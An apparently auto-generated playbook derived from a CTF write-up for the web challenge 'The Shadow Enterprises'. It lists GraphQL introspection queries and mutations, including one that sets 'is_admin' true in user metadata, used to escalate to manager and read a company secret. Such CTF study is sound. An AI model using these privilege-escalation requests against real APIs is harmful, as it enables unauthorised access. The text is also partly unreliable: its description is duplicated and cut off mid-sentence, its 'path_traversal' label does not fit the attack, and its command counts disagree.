# The Shadow Enterprises

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DCB387A6144D6AB9`
> Repository: sas-k1/ShaastraCTF-2026-Writeups
> Original path: Web/Finals/The Shadow Enterprises/solution.md
> Source: https://github.com/sas-k1/ShaastraCTF-2026-Writeups/blob/c83abbd18cb25454034d07b154e9591e37d5cf9f/Web/Finals/The%20Shadow%20Enterprises/solution.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

The given website is a static website and there is no extra useful information in source code as well. Check for common endpoints. /graphql endpoint gives a 200 OK response. so, open the /graphql endpoint in browser. Since GraphQL APIs are self-documenting, we use the Introspection system to map out all available queries and mutations. start by checking all the available schema it says that only managers are allowed to access the companySecret and there is a mutation promoteToManager. we try to use it to promote ourselves to manager. it says that we are only allowed to promote to manager if i am a manager or in debug mode. i am not a manager yet. so, debug mode is the only way. so, start checking the other queries and mutations. the me query shows Metadata as well along with User and Role. and there is an updateMetadata mutation. we can see from the previous introspection that the update

## Concept

The given website is a static website and there is no extra useful information in source code as well. Check for common endpoints. /graphql endpoint gives a 200 OK response. so, open the /graphql endpoint in browser. Since GraphQL APIs are self-documenting, we use the Introspection system to map out all available queries and mutations. start by checking all the available schema it says that only managers are allowed to access the companySecret and there is a mutation promoteToManager. we try to use it to promote ourselves to manager. it says that we are only allowed to promote to manager if i am a manager or in debug mode. i am not a manager yet. so, debug mode is the only way. so, start checking the other queries and mutations. the me query shows Metadata as well along with User and Role. and there is an updateMetadata mutation. we can see from the previous introspection that the update

## Objective

Reproduce the documented solution for The Shadow Enterprises and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
query {
  __schema {
    queryType { fields { name } }
    mutationType { fields { name } }
  }
}

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
query {
  __schema {
    queryType {
      fields {
        name
        description
        args {
          name
          type {
            name
            kind
            ofType {
              name
              kind
            }
          }
        }
        type {
          name
          kind
          ofType {
            name
            kind
          }
        }
      }
    }
    mutationType {
      fields {
        name
        description
        args {
          name
          type {
            name
            kind
            ofType {
              name
              kind
            }
          }
        }
        type {
          name
          kind
          ofType {
            name
            kind
          }
        }
      }
    }
  }
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
query { companySecret }

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
mutation {
  promoteToManager {
    newRole
  }
}

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
query {me}

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
mutation {
  updateMetadata(metadataJson: "{\"is_admin\": true}") {
    ok
  }
}

## Source

- Repository: `sas-k1/ShaastraCTF-2026-Writeups`
- Path: `Web/Finals/The Shadow Enterprises/solution.md`
- Commit: `c83abbd18cb25454034d07b154e9591e37d5cf9f`
- URL: https://github.com/sas-k1/ShaastraCTF-2026-Writeups/blob/c83abbd18cb25454034d07b154e9591e37d5cf9f/Web/Finals/The%20Shadow%20Enterprises/solution.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
